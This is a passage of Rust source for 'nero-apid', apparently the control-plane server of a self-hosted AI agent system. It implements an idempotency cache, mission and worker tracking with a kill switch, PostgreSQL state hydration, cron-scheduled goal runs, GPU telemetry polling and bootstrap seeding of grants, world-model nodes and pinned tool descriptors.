//! NERO AI v4.0 — 100% Rust Axum Control Plane & Mission Control Server (`nero-apid`).
//!
//! Unifies the entire NERO OS into a single compiled, memory-safe, zero-GC Rust workspace:
//! - Mission Control v4.0 HTML UI + REST + SSE + Prometheus `/metrics` + W3C `traceparent`
//! - Live Zero-Trust Tool & MCP 2026-07-28 Gateway (OPA v1 + Valkey 9 + Anti-SSRF + CaMeL)
//! - Single-GPU RTX 5070 Ti 16 GB Lease Manager + OpenAI-Compatible Model Router
//! - 10D Bi-Temporal Memory + HippoRAG 2 PPR + JetBrains Observation Masking + Claim-Check
//! - World Model + Persistent Goals + Bounded Spawner + MAST Guard + 11-Stage RSI + Dreaming + Arenas

mod approvals;
mod knowledge;
mod library;
mod memory_choice;
pub mod observability;
pub mod pg_store;
mod sentinel_alerts;
mod sentinel_chat;
mod sentinel_diagnosis;
mod sentinel_discovery;
mod sentinel_history;
mod sentinel_inventory;
mod sentinel_monitors;
mod sentinel_notes;

use crate::observability::{
    AiTelemetryPoint, ObservabilityEngine, OpenInferenceSpan, PortalEndpointStatus,
    VectorSearchReq, VectorSyncReport,
};
use crate::pg_store::{PgPersistenceStatus, PgStore};
use axum::{
    extract::{Path, Query, Request, State},
    http::{header, HeaderMap, HeaderValue, StatusCode},
    middleware::{self, Next},
    response::{
        sse::{Event as SseEvent, KeepAlive, Sse},
        Html, IntoResponse, Response,
    },
    routing::{delete, get, patch, post, put},
    Json, Router,
};
use jiff::Timestamp;
use nero_cognitive::{
    AgentSpawner, EphemeralAgentSpec, Goal, GoalHorizon, GoalManager, GoalStatus, InitiativePolicy,
    MastRuntimeGuard, MissionBudget, ReflexDecision, ReflexRouter, SpawnParams, WorldModel,
    WorldNode, WorldNodeType,
};
use nero_contracts::{
    AutonomyLevel, McpToolPin, MemoryAccess, MemoryChoice, MemoryMode, PersistentGrant,
    PolicyDecisionKind, RiskClass,
};
use nero_evolution::{
    DreamingEngine, DreamingSession, DreamingTrigger, IndependentEvaluator, ModelArena,
    RecursiveSelfImprovementEngine, SkillFactory,
};
use nero_gpu_manager::{probe_nvidia_smi, GpuResourceManager, HardwareGpuSample};
use nero_harness::{
    compute_descriptor_sha256, dispatch_and_execute_tool, dispatch_tool_with_hooks,
    execute_wasm_sandbox, next_matching_utc, run_agent_turn, AgentTurnInput, CompactionReport,
    CreateScheduleRequest, CriterionProof, EphemeralTurn, GoalRun, HarnessSession, HookEvaluation,
    HookInvocation, HookSpec, HookVerdictKind, McpServerConfig, NeroHarness, ScheduledJob,
    SessionEventInput, SessionLogStore, SessionSummary, StartGoalRequest, ToolDispatchRequest,
    ToolDispatchResult, ToolExecutor, WasmExecRequest, WasmExecResult,
};
use nero_memory::{
    artifacts::{ClaimCheckStore, PackedPayload},
    context::{MaskedHistoryResult, ObservationEntry, ObservationMasker},
    MemoryItem, MemoryKind, MemorySearchResult, MemoryTrust, PermanentMemoryEngine,
};
use nero_model_router::{ChatCompletionRequest, EmbeddingsRequest, ModelRouter};
use nero_sentinel::{
    fleet::{ChaosScenario, DatabaseComplianceReport, FleetIndexBy, FleetQueryResult},
    forecaster::{ForecastRequest, ForecastResult},
    hypopg::{HypoPgEvaluationInput, HypoPgRecommendation},
    proxmox::ProxmoxClusterSnapshot,
    ralph::{RalphDecisionRequest, RalphVerdict},
    sql_guard::{SqlGuardMode, SqlGuardVerdict},
    sql_packs::DiagnosticSqlPack,
    NeroSentinelEngine,
};
use nero_tool_gateway::{egress::EgressDecision, AuditVerification, ToolGateway};
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::collections::HashMap;
use std::convert::Infallible;
use std::sync::{
    atomic::{AtomicU64, Ordering},
    Arc, RwLock,
};
use std::time::{Duration, Instant};
use tokio::task::AbortHandle;
use tokio_stream::wrappers::ReceiverStream;
use uuid::Uuid;

const MISSION_CONTROL_HTML: &str = include_str!("static/index.html");
const PUBLIC_SITE_HTML: &str = include_str!("../../../site/index.html");
const LLMS_TXT: &str = include_str!("../../../llms.txt");
pub const VERSION: &str = "1.0.3";

/// Startup summary of rows hydrated from PostgreSQL 19.0 into `nero-apid`.
#[derive(Debug, Clone, Copy, Default, Serialize, Deserialize)]
pub struct HydrationReport {
    pub memories: usize,
    pub missions: usize,
    pub goals: usize,
    pub sessions: usize,
    pub goal_runs: usize,
    pub schedules: usize,
    pub targets: usize,
    pub errors: usize,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum MissionStatus {
    Queued,
    Running,
    Paused,
    AwaitingApproval,
    Completed,
    Failed,
    Cancelled,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct Mission {
    pub id: String,
    pub title: String,
    pub objective: String,
    pub assigned_agent: String,
    pub status: MissionStatus,
    pub priority: u8,
    pub reflex_queue: String,
    pub category: String,
    #[serde(default)]
    pub memory_area: MemoryChoice,
    pub created_at: Timestamp,
    pub updated_at: Timestamp,
}

const MAX_IDEMPOTENCY_ENTRIES: usize = 2048;
const IDEMPOTENCY_TTL: Duration = Duration::from_secs(900);

#[derive(Clone)]
struct IdempotencyEntry {
    fingerprint: [u8; 32],
    status: StatusCode,
    body: serde_json::Value,
    stored_at: Instant,
}

enum IdempotencyLookup {
    Miss,
    Hit(StatusCode, serde_json::Value),
    Conflict,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
struct PersistedIdempotencyRecord {
    fingerprint: Vec<u8>,
    status: u16,
    body: serde_json::Value,
}

/// Bounded, TTL-expiring, principal-scoped, payload-fingerprinted idempotency cache
/// backed by Valkey 9 (`SET ... EX 900` / `GET`) when configured so keys survive restarts.
/// - Keys are namespaced by `(principal, route, Idempotency-Key)`.
/// - Reusing a key with a DIFFERENT request payload returns `IdempotencyLookup::Conflict` (`HTTP 409`).
/// - Entries expire after 15 minutes (`IDEMPOTENCY_TTL`); failed (`503`) writes are never cached.
struct IdempotencyCache {
    entries: RwLock<HashMap<String, IdempotencyEntry>>,
    locks: RwLock<HashMap<String, Arc<tokio::sync::Mutex<()>>>>,
}

impl IdempotencyCache {
    fn new() -> Self {
        Self {
            entries: RwLock::new(HashMap::new()),
            locks: RwLock::new(HashMap::new()),
        }
    }

    async fn lock_key(&self, key: &str) -> tokio::sync::OwnedMutexGuard<()> {
        let mutex = {
            let mut g = self.locks.write().unwrap_or_else(|e| e.into_inner());
            if g.len() >= MAX_IDEMPOTENCY_ENTRIES {
                g.retain(|_, m| Arc::strong_count(m) > 1);
            }
            Arc::clone(
                g.entry(key.to_string())
                    .or_insert_with(|| Arc::new(tokio::sync::Mutex::new(()))),
            )
        };
        mutex.lock_owned().await
    }

    async fn lookup_durable(
        &self,
        gateway: &ToolGateway,
        key: &str,
        fingerprint: [u8; 32],
    ) -> IdempotencyLookup {
        match self.lookup(key, fingerprint) {
            IdempotencyLookup::Miss => {}
            other => return other,
        }
        if let Some(vk) = gateway.valkey_client() {
            if let Ok(Some(raw)) = vk.get_idempotency(key).await {
                if let Ok(rec) = serde_json::from_str::<PersistedIdempotencyRecord>(&raw) {
                    if rec.fingerprint.as_slice() != fingerprint.as_slice() {
                        return IdempotencyLookup::Conflict;
                    }
                    let status = StatusCode::from_u16(rec.status).unwrap_or(StatusCode::OK);
                    self.put(key.to_string(), fingerprint, status, rec.body.clone());
                    return IdempotencyLookup::Hit(status, rec.body);
                }
            }
        }
        IdempotencyLookup::Miss
    }

    async fn put_durable(
        &self,
        gateway: &ToolGateway,
        key: String,
        fingerprint: [u8; 32],
        status: StatusCode,
        body: serde_json::Value,
    ) {
        if let Some(vk) = gateway.valkey_client() {
            let rec = PersistedIdempotencyRecord {
                fingerprint: fingerprint.to_vec(),
                status: status.as_u16(),
                body: body.clone(),
            };
            if let Ok(raw) = serde_json::to_string(&rec) {
                let _ = vk
                    .set_idempotency_ex(&key, &raw, IDEMPOTENCY_TTL.as_secs())
                    .await;
            }
        }
        self.put(key, fingerprint, status, body);
    }

    fn lookup(&self, key: &str, fingerprint: [u8; 32]) -> IdempotencyLookup {
        let now = Instant::now();
        let entry = {
            let g = self.entries.read().unwrap_or_else(|e| e.into_inner());
            g.get(key).cloned()
        };
        let Some(e) = entry else {
            return IdempotencyLookup::Miss;
        };
        if now.duration_since(e.stored_at) > IDEMPOTENCY_TTL {
            self.entries
                .write()
                .unwrap_or_else(|err| err.into_inner())
                .remove(key);
            return IdempotencyLookup::Miss;
        }
        if e.fingerprint != fingerprint {
            return IdempotencyLookup::Conflict;
        }
        IdempotencyLookup::Hit(e.status, e.body)
    }

    fn put(&self, key: String, fingerprint: [u8; 32], status: StatusCode, body: serde_json::Value) {
        let now = Instant::now();
        let mut g = self.entries.write().unwrap_or_else(|e| e.into_inner());
        g.retain(|_, e| now.duration_since(e.stored_at) <= IDEMPOTENCY_TTL);
        if g.len() >= MAX_IDEMPOTENCY_ENTRIES {
            g.clear();
        }
        g.insert(
            key,
            IdempotencyEntry {
                fingerprint,
                status,
                body,
                stored_at: now,
            },
        );
    }
}

fn json_error((code, message): (StatusCode, String)) -> (StatusCode, Json<serde_json::Value>) {
    (code, Json(serde_json::json!({ "error": message })))
}

fn request_fingerprint<T: Serialize>(req: &T) -> [u8; 32] {
    let bytes = serde_json::to_vec(req).unwrap_or_default();
    let mut h = Sha256::new();
    h.update(&bytes);
    h.finalize().into()
}

fn extract_idempotency_key(
    headers: &HeaderMap,
    gateway: &ToolGateway,
    route: &str,
) -> Option<String> {
    let raw = headers
        .get("idempotency-key")
        .and_then(|v| v.to_str().ok())
        .map(str::trim)?;
    if raw.is_empty() || raw.len() > 128 || !raw.bytes().all(|b| (0x21..=0x7E).contains(&b)) {
        return None;
    }
    let principal = if gateway.verify_admin_headers(headers) {
        "admin"
    } else {
        "loopback"
    };
    Some(format!("{principal}:{route}:{raw}"))
}

/// Unified Rust runtime state powering `nero-apid`.
pub struct NeroControlPlane {
    pub gateway: Arc<ToolGateway>,
    pub gpu: Arc<GpuResourceManager>,
    pub router: Arc<ModelRouter>,
    pub memory: Arc<PermanentMemoryEngine>,
    pub artifacts: ClaimCheckStore,
    pub world: WorldModel,
    pub goals: GoalManager,
    pub spawner: AgentSpawner,
    pub mast: MastRuntimeGuard,
    pub evaluator: IndependentEvaluator,
    pub rsi: RecursiveSelfImprovementEngine,
    pub dreaming: DreamingEngine,
    pub skills: SkillFactory,
    pub arena: ModelArena,
    pub sentinel: Arc<NeroSentinelEngine>,
    pub harness: NeroHarness,
    pub observability: ObservabilityEngine,
    pub pg: Arc<PgStore>,
    database_addr: Option<String>,
    gpu_manager_url: Option<String>,
    gpu_http: reqwest::Client,
    missions: RwLock<HashMap<String, Mission>>,
    mission_locks: RwLock<HashMap<String, Arc<tokio::sync::Mutex<()>>>>,
    active_workers: RwLock<HashMap<String, AbortHandle>>,
    direct_exec_dataflow: RwLock<HashMap<String, (bool, bool)>>,
    memory_write_lock: tokio::sync::Mutex<()>,
    choice: memory_choice::ChoiceInForce,
    /// Keeps the in-memory inventory and its PostgreSQL copy in step.
    inventory_lock: tokio::sync::Mutex<()>,
    notices: sentinel_alerts::Notices,
    approvals: Arc<approvals::ApprovalDesk>,
    library: library::Library,
    /// Held while the model works on a diagnosis.
    diagnosing: tokio::sync::Mutex<()>,
    /// Result of the last search for databases, locked while one is running.
    discovery: tokio::sync::Mutex<Option<sentinel_discovery::Search>>,
    idempotency: IdempotencyCache,
    require_operator_auth: bool,
    http_requests_total: AtomicU64,
}

impl NeroControlPlane {
    /// Creates a fully seeded Rust NERO AI control plane wired to the provided Rust daemons.
    #[must_use]
    pub fn new(
        gateway: Arc<ToolGateway>,
        gpu: Arc<GpuResourceManager>,
        router: Arc<ModelRouter>,
    ) -> Self {
        let database_addr = std::env::var("NERO_DATABASE_URL")
            .ok()
            .and_then(|u| parse_postgres_host_port(&u));
        let gpu_manager_url = std::env::var("NERO_GPU_MANAGER_URL")
            .ok()
            .map(|s| s.trim().trim_end_matches('/').to_string())
            .filter(|s| !s.is_empty());
        let gpu_http = reqwest::Client::builder()
            .timeout(std::time::Duration::from_secs(3))
            .build()
            .unwrap_or_else(|_| reqwest::Client::new());
        let require_operator_auth =
            std::env::var("NERO_REQUIRE_OPERATOR_AUTH").is_ok_and(|v| v.trim() == "1");
        let state = Self {
            gateway,
            gpu,
            router,
            memory: Arc::new(PermanentMemoryEngine::new(true)),
            artifacts: ClaimCheckStore::default(),
            world: WorldModel::new(),
            goals: GoalManager::new(),
            spawner: AgentSpawner::new(),
            mast: MastRuntimeGuard::new(3),
            evaluator: IndependentEvaluator::new(),
            rsi: RecursiveSelfImprovementEngine::new(),
            dreaming: DreamingEngine::new(),
            skills: SkillFactory::new(true),
            arena: ModelArena::new(14_800),
            sentinel: Arc::new(NeroSentinelEngine::new()),
            harness: NeroHarness::new(),
            observability: ObservabilityEngine::from_env(),
            pg: Arc::new(PgStore::from_env()),
            database_addr,
            gpu_manager_url,
            gpu_http,
            missions: RwLock::new(HashMap::new()),
            mission_locks: RwLock::new(HashMap::new()),
            active_workers: RwLock::new(HashMap::new()),
            direct_exec_dataflow: RwLock::new(HashMap::new()),
            memory_write_lock: tokio::sync::Mutex::new(()),
            choice: memory_choice::ChoiceInForce::default(),
            inventory_lock: tokio::sync::Mutex::new(()),
            notices: sentinel_alerts::Notices::from_env(),
            approvals: Arc::default(),
            library: library::Library::from_env(),
            diagnosing: tokio::sync::Mutex::new(()),
            discovery: tokio::sync::Mutex::new(None),
            idempotency: IdempotencyCache::new(),
            require_operator_auth,
            http_requests_total: AtomicU64::new(0),
        };
        state.seed_bootstrap_state();
        state
            .harness
            .tools
            .connect_databases(Arc::new(sentinel_chat::SentinelTools {
                sentinel: Arc::clone(&state.sentinel),
                pg: Arc::clone(&state.pg),
                router: Arc::clone(&state.router),
                approvals: Arc::clone(&state.approvals),
            }));
        state
    }

    /// Enables strict operator token authentication on all `/api/v1/*`, `/v1/*`, and `/mcp`
    /// endpoints (exempting `/api/v1/health`, `/`, `/site`, `/llms.txt`, `/metrics`).
    #[must_use]
    pub fn with_require_operator_auth(mut self, enabled: bool) -> Self {
        self.require_operator_auth = enabled;
        self
    }

    /// Acquires an exclusive async lock for a single mission ID so concurrent `execute` /
    /// `pause` / `cancel` calls never race or spawn duplicate workers.
    pub async fn lock_mission(&self, mission_id: &str) -> tokio::sync::OwnedMutexGuard<()> {
        let mutex = {
            let mut g = self
                .mission_locks
                .write()
                .unwrap_or_else(|e| e.into_inner());
            Arc::clone(
                g.entry(mission_id.to_string())
                    .or_insert_with(|| Arc::new(tokio::sync::Mutex::new(()))),
            )
        };
        mutex.lock_owned().await
    }

    /// Aborts a specific tracked background worker (e.g. `mission:<id>` or `cron:<id>`).
    pub fn cancel_worker(&self, worker_key: &str) -> bool {
        let handle = self
            .active_workers
            .write()
            .unwrap_or_else(|e| e.into_inner())
            .remove(worker_key);
        if let Some(h) = handle {
            h.abort();
            true
        } else {
            false
        }
    }

    /// Aborts ALL tracked background workers immediately (invoked when Kill Switch activates).
    pub fn cancel_all_workers(&self) -> usize {
        let handles: Vec<AbortHandle> = {
            let mut g = self
                .active_workers
                .write()
                .unwrap_or_else(|e| e.into_inner());
            g.drain().map(|(_, h)| h).collect()
        };
        let n = handles.len();
        for h in handles {
            h.abort();
        }
        n
    }

    /// Hydrates persisted memory items, missions, goals, sessions, `/goal` runs & schedules
    /// from PostgreSQL 19.0 on startup so restarts preserve full durable OS state.
    pub async fn hydrate_from_pg(&self) -> HydrationReport {
        let mut rep = HydrationReport::default();
        if !self.pg.is_configured() {
            return rep;
        }
        if let Err((_, e)) = self.memory_choice().await {
            rep.errors += 1;
            eprintln!("[hydrate_from_pg] {e}");
        }
        match self.pg.load_memory_items().await {
            Ok(items) => {
                for item in items {
                    let _ = self.memory.ingest(item);
                    rep.memories += 1;
                }
            }
            Err(e) => {
                rep.errors += 1;
                eprintln!("[hydrate_from_pg] memory.items load failed: {e}");
            }
        }
        match self.pg.load_missions().await {
            Ok(missions) => {
                let mut g = self.missions.write().unwrap_or_else(|e| e.into_inner());
                for m in missions {
                    g.insert(m.id.clone(), m);
                    rep.missions += 1;
                }
            }
            Err(e) => {
                rep.errors += 1;
                eprintln!("[hydrate_from_pg] tasks.missions load failed: {e}");
            }
        }
        match self.pg.load_goals().await {
            Ok(goals) => {
                let existing_ids: std::collections::HashSet<String> =
                    self.goals.list_goals().into_iter().map(|g| g.id).collect();
                for goal in goals {
                    if !existing_ids.contains(&goal.id) {
                        let _ = self.goals.create_goal(goal);
                        rep.goals += 1;
                    }
                }
            }
            Err(e) => {
                rep.errors += 1;
                eprintln!("[hydrate_from_pg] goals.items load failed: {e}");
            }
        }
        match self.pg.load_sessions().await {
            Ok(sessions) => {
                for sess in sessions {
                    self.harness.sessions.restore(sess);
                    rep.sessions += 1;
                }
            }
            Err(e) => {
                rep.errors += 1;
                eprintln!("[hydrate_from_pg] tasks.harness_sessions load failed: {e}");
            }
        }
        match self.pg.load_goal_runs().await {
            Ok(runs) => {
                for run in runs {
                    self.harness.goals.restore_run(run);
                    rep.goal_runs += 1;
                }
            }
            Err(e) => {
                rep.errors += 1;
                eprintln!("[hydrate_from_pg] tasks.goal_runs load failed: {e}");
            }
        }
        match self.pg.load_scheduled_jobs().await {
            Ok(jobs) => {
                for job in jobs {
                    self.harness.scheduler.restore_job(job);
                    rep.schedules += 1;
                }
            }
            Err(e) => {
                rep.errors += 1;
                eprintln!("[hydrate_from_pg] tasks.scheduled_jobs load failed: {e}");
            }
        }
        match self.pg.load_sentinel_targets().await {
            Ok(targets) => {
                for target in targets {
                    match self.sentinel.fleet.register(target) {
                        Ok(()) => rep.targets += 1,
                        Err(e) => {
                            rep.errors += 1;
                            eprintln!("[hydrate_from_pg] sentinel.targets row refused: {e}");
                        }
                    }
                }
            }
            Err(e) => {
                rep.errors += 1;
                eprintln!("[hydrate_from_pg] sentinel.targets load failed: {e}");
            }
        }
        match self.pg.load_sentinel_monitors().await {
            Ok(monitors) => {
                for monitor in monitors {
                    if let Err(e) = self.sentinel.monitors.register(monitor) {
                        rep.errors += 1;
                        eprintln!("[hydrate_from_pg] sentinel.monitors row refused: {e}");
                    }
                }
            }
            Err(e) => {
                rep.errors += 1;
                eprintln!("[hydrate_from_pg] sentinel.monitors load failed: {e}");
            }
        }
        match self.pg.load_sentinel_alerts().await {
            Ok(alerts) => self.sentinel.alerts.restore(alerts),
            Err(e) => {
                rep.errors += 1;
                eprintln!("[hydrate_from_pg] sentinel.alerts load failed: {e}");
            }
        }
        match self.pg.load_own_notes().await {
            Ok(notes) => {
                for note in notes {
                    if let Err(e) = self.sentinel.notes.put(note) {
                        rep.errors += 1;
                        eprintln!("[hydrate_from_pg] note refused: {e}");
                    }
                }
            }
            Err(e) => {
                rep.errors += 1;
                eprintln!("[hydrate_from_pg] notes load failed: {e}");
            }
        }
        match self.pg.load_approvals().await {
            Ok(approvals) => self.approvals.restore(approvals).await,
            Err(e) => {
                rep.errors += 1;
                eprintln!("[hydrate_from_pg] security.approvals load failed: {e}");
            }
        }
        rep
    }

    /// Atomically claims enabled cron schedules due at the current UTC minute (single write lock
    /// prevents duplicate concurrent triggers), obeys the global Kill Switch, spawns a tracked
    /// cancellable background execution step for each launched `/goal` run, and persists checkpoints.
    pub async fn tick_due_schedules(self: &Arc<Self>) -> Vec<String> {
        if self.gateway.kill_switch_enabled() {
            return Vec::new();
        }
        let now = Timestamp::now();
        let due = self.harness.scheduler.claim_due_jobs_at(now);
        let mut launched = Vec::with_capacity(due.len());
        for job in due {
            // Durable cross-restart / multi-replica claim inside PostgreSQL 19.0 when configured.
            if self.pg.is_configured() {
                match self.pg.try_claim_scheduled_job(&job.id, now).await {
                    Ok(true) => {}
                    Ok(false) => continue,
                    Err(e) => {
                        let _ = self.pg.record_write("cron.try_claim", Err(e));
                        continue;
                    }
                }
            }
            let run = self.harness.goals.prepare_run(&StartGoalRequest {
                objective: format!("[Cron: {}] {}", job.name, job.prompt),
                profile: job.profile.clone(),
                max_iterations: 4,
                memory_mode: MemoryMode::Standard,
                memory_area: Some(job.memory_area),
                enable_tools: true,
                acceptance_criteria: vec!["scheduled_objective_verified".to_string()],
            });
            if self
                .pg
                .record_write("cron.upsert_goal_run", self.pg.upsert_goal_run(&run).await)
                .is_err()
            {
                continue;
            }
            self.harness.goals.commit_run(run.clone());
            if let Some(updated) = self
                .harness
                .scheduler
                .update_last_status(&job.id, format!("cron_running_goal:{}", run.id))
            {
                let _ = self.pg.record_write(
                    "cron.upsert_scheduled_job",
                    self.pg.upsert_scheduled_job(&updated).await,
                );
            }

            let cp_bg = Arc::clone(self);
            let job_id = job.id.clone();
            let run_id = run.id.clone();
            let worker_key = format!("cron:{job_id}");
            let worker_key_bg = worker_key.clone();
            let jh = tokio::spawn(async move {
                if cp_bg.gateway.kill_switch_enabled() {
                    cp_bg
                        .active_workers
                        .write()
                        .unwrap_or_else(|e| e.into_inner())
                        .remove(&worker_key_bg);
                    return;
                }
                let step_res = tokio::time::timeout(
                    std::time::Duration::from_secs(90),
                    cp_bg.harness.goals.step_once(
                        &run_id,
                        &cp_bg.harness.hooks,
                        &cp_bg.gateway,
                        &cp_bg.harness.tools,
                        &cp_bg.router,
                        &cp_bg.memory,
                        &cp_bg.harness.skills,
                        &[],
                        &[],
                        false,
                    ),
                )
                .await;
                cp_bg.store_unsaved_memories().await;
                let final_status = match step_res {
                    Ok(Some(stepped)) => {
                        let _ = cp_bg.pg.record_write(
                            "cron.step.upsert_goal_run",
                            cp_bg.pg.upsert_goal_run(&stepped).await,
                        );
                        format!(
                            "cron_step_executed:{}:iter={}",
                            stepped.id, stepped.current_iteration
                        )
                    }
                    Ok(None) => format!("cron_goal_missing:{run_id}"),
                    Err(_) => format!("cron_step_timeout:{run_id}"),
                };
                if let Some(updated) = cp_bg
                    .harness
                    .scheduler
                    .update_last_status(&job_id, final_status)
                {
                    let _ = cp_bg.pg.record_write(
                        "cron.step.upsert_scheduled_job",
                        cp_bg.pg.upsert_scheduled_job(&updated).await,
                    );
                }
                cp_bg
                    .active_workers
                    .write()
                    .unwrap_or_else(|e| e.into_inner())
                    .remove(&worker_key_bg);
            });
            self.active_workers
                .write()
                .unwrap_or_else(|e| e.into_inner())
                .insert(worker_key, jh.abort_handle());

            launched.push(job.id);
        }
        launched
    }

    /// Spawns the lightweight background Tokio cron worker waking every 30s to execute due schedules.
    pub fn spawn_cron_worker(cp: Arc<Self>) {
        tokio::spawn(async move {
            let mut ticker = tokio::time::interval(std::time::Duration::from_secs(30));
            // Skip immediate first tick at t=0 so startup completes cleanly before checking.
            ticker.tick().await;
            loop {
                ticker.tick().await;
                let _ = cp.tick_due_schedules().await;
            }
        });
    }

    /// Fetches live physical GPU telemetry with least privilege:
    /// prefers dedicated `nero-gpu-managerd` (`NERO_GPU_MANAGER_URL`) over internal network so
    /// `nero-apid` never needs `/dev/dxg` mounted; falls back to local `probe_nvidia_smi()` only
    /// when `NERO_GPU_MANAGER_URL` is unset (standalone native binary).
    pub async fn fetch_hardware_gpu_sample(&self) -> Option<HardwareGpuSample> {
        if let Some(ref base) = self.gpu_manager_url {
            let url = format!("{base}/v1/hardware");
            if let Ok(resp) = self.gpu_http.get(&url).send().await {
                if resp.status().is_success() {
                    if let Ok(sample) = resp.json::<HardwareGpuSample>().await {
                        if sample.nvidia_smi_available {
                            return Some(sample);
                        }
                    }
                }
            }
            return None;
        }
        probe_nvidia_smi().await
    }

    /// Spawns a lightweight 15s hardware GPU sensor poller (`nero-gpu-managerd` HTTP or local `nvidia-smi`)
    /// so VictoriaMetrics and Grafana continuously record real physical RTX 5070 Ti metrics.
    pub fn spawn_gpu_sensor_poller(cp: Arc<Self>) {
        tokio::spawn(async move {
            let mut ticker = tokio::time::interval(std::time::Duration::from_secs(15));
            loop {
                ticker.tick().await;
                if let Some(sample) = cp.fetch_hardware_gpu_sample().await {
                    cp.gpu.update_physical_sample(&sample).await;
                }
            }
        });
    }

    /// Checks live reachability of the configured PostgreSQL 19.0 datastore.
    pub async fn check_postgres_reachable(&self) -> bool {
        if self.pg.ping().await {
            return true;
        }
        let Some(ref addr) = self.database_addr else {
            return false;
        };
        tokio::time::timeout(
            std::time::Duration::from_millis(500),
            tokio::net::TcpStream::connect(addr),
        )
        .await
        .is_ok_and(|res| res.is_ok())
    }

    fn seed_bootstrap_state(&self) {
        self.gateway.upsert_grant(PersistentGrant {
            id: "grant-sandbox-autonomous".to_string(),
            description: "Full autonomous Rust engineering inside personal sandbox/lab".to_string(),
            active: true,
            projects: vec![
                "nero-ai".to_string(),
                "pg-lab".to_string(),
                "personal-*".to_string(),
            ],
            environments: vec!["sandbox".to_string(), "lab".to_string(), "dev".to_string()],
            agents: vec!["*".to_string()],
            tools: vec!["*".to_string()],
            max_risk_class: RiskClass::R3,
            allow_auto_deploy_low_risk: true,
            allow_dynamic_spawn: true,
            expires_at: None,
        });

        // Cryptographically SHA-256 pin every built-in `nero-local` MCP tool descriptor
        for (tool_name, _desc, sha) in
            builtin_mcp_tool_descriptors(&self.harness.tools, MemoryChoice::All)
        {
            self.gateway.pin_mcp_tool(McpToolPin {
                server_id: "nero-local".to_string(),
                tool_name,
                descriptor_sha256: sha,
                approved_by: "bootstrap:nero-local".to_string(),
                pinned_at: Timestamp::now(),
            });
        }

        for (key, ntype, name) in [
            ("host:proxmox", WorldNodeType::Server, "Proxmox VE"),
            ("vm:vm-data", WorldNodeType::Vm, "vm-data (PG19 + Valkey 9)"),
            ("vm:vm-control", WorldNodeType::Vm, "vm-control (Rust OS)"),
            ("db:nero-pg19", WorldNodeType::Database, "PostgreSQL 19.0"),
            (
                "hw:rtx-5070-ti",
                WorldNodeType::Hardware,
                "RTX 5070 Ti 16 GB",
            ),
        ] {
            self.world.upsert_node(WorldNode {
                external_key: key.to_string(),
                node_type: ntype,
                name: name.to_string(),
                status: "unknown".to_string(),
            });
        }
        self.world.link("vm:vm-data", "runs_on", "host:proxmox");
        self.world.link("db:nero-pg19", "runs_on", "vm:vm-data");
        self.world
            .link("vm:vm-control", "depends_on", "db:nero-pg19");

        let goal = self.goals.create_goal(Goal {
            id: Uuid::new_v4().to_string(),
            horizon: GoalHorizon::Long,
            title: "Evolve NERO AI v4.0 Rust-First OS".to_string(),
            description: "Maximize Rust core reliability, Arena scores, and zero-trust security."
                .to_string(),
            status: GoalStatus::Proposed,
            initiative_policy: InitiativePolicy::ExecuteAutonomous,
            priority: 9,
            success_criteria: vec![
                "Phase 0 Rust Arena benchmark completed on RTX 5070 Ti".to_string(),
                "All CI gates green including live multi-process E2E".to_string(),
            ],
            trigger_event_types: vec![
                "rust_ci_failed".to_string(),
                "new_hf_model".to_string(),
                "backup_failed".to_string(),
            ],
            authorized_by: None,
        });
        let _ = self
            .goals
            .authorize_goal(&goal.id, "owner", InitiativePolicy::ExecuteAutonomous);

        let mut milestone = MemoryItem::new(
            MemoryKind::Autobiographical,
            "nero:v0.8-rust-os",
            "NERO AI v0.8.0 runs on a 12-crate pure-Rust OS with PostgreSQL 19.0 (FORCE RLS + pgvector 1.0), Valkey 9, OPA v1, real ReAct tool harness (SearXNG web_search, Anti-SSRF web_fetch, MCP JSON-RPC 2.0, disk skills, 9 hooks), Ghost/Blackbox memory isolation, and local address routing.",
            MemoryTrust::User,
        );
        milestone.source_type = "manual".to_string();
        milestone.source_ref = "bootstrap:v4-rust".to_string();
        milestone.area = nero_contracts::MemoryArea::Work;
        milestone.confidence = 1.0;
        milestone.importance_score = 1.0;
        milestone.tags = vec![
            "milestone".to_string(),
            "v4".to_string(),
            "rust".to_string(),
        ];
        let _ = self.memory.ingest(milestone);
    }

    pub fn list_missions(&self) -> Vec<Mission> {
        self.missions
            .read()
            .unwrap_or_else(|e| e.into_inner())
            .values()
            .cloned()
            .collect()
    }
}

// =============================================================================
// HTTP Request Payloads
// =============================================================================

#[derive(Debug, Serialize, Deserialize)]
struct CreateMissionReq {
    title: String,
    objective: String,
    assigned_agent: Option<String>,
    priority: Option<u8>,
    #[serde(default)]
    memory_area: Option<MemoryChoice>,
}

#[derive(Debug, Deserialize)]
struct PriorityReq {
    priority: u8,
}

#[derive(Debug, Deserialize)]
struct AuthorizeGoalReq {
    initiative_policy: InitiativePolicy,
}

#[derive(Debug, Deserialize)]
struct MemorySearchReq {
    query: String,
    #[serde(default = "default_scopes")]
    allowed_scopes: Vec<String>,
    #[serde(default)]
    allow_private: bool,
    #[serde(default = "default_limit")]
    limit: usize,
    #[serde(default)]
    memory_area: Option<MemoryChoice>,
}

fn default_scopes() -> Vec<String> {
    vec!["global".to_string(), "shared:agents".to_string()]
}
const fn default_limit() -> usize {
    10
}

#[derive(Debug, Deserialize)]
struct MaskObservationsReq {
    observations: Vec<ObservationEntry>,
    #[serde(default = "default_keep_recent")]
    keep_recent: usize,
    #[serde(default = "default_min_mask_chars")]
    min_chars_to_mask: usize,
}

const fn default_keep_recent() -> usize {
    4
}
const fn default_min_mask_chars() -> usize {
    400
}

#[derive(Debug, Deserialize)]
struct ClaimCheckReq {
    payload_text: String,
    #[serde(default = "default_content_type")]
    content_type: String,
}

fn default_content_type() -> String {
    "text/plain; charset=utf-8".to_string()
}

#[derive(Debug, Deserialize)]
struct ReflexReq {
    text: String,
}

#[derive(Debug, Deserialize)]
struct SpawnReq {
    mission_id: String,
    #[serde(default = "default_parent_agent")]
    parent_agent: String,
    #[serde(default)]
    parent_depth: u8,
    specialist_role: String,
    requested_tools: Vec<String>,
    #[serde(default = "default_global_scope")]
    requested_scopes: Vec<String>,
    #[serde(default = "default_l2")]
    requested_autonomy: AutonomyLevel,
    success_criteria: String,
    #[serde(default = "default_ttl")]
    ttl_seconds: u64,
}

fn default_parent_agent() -> String {
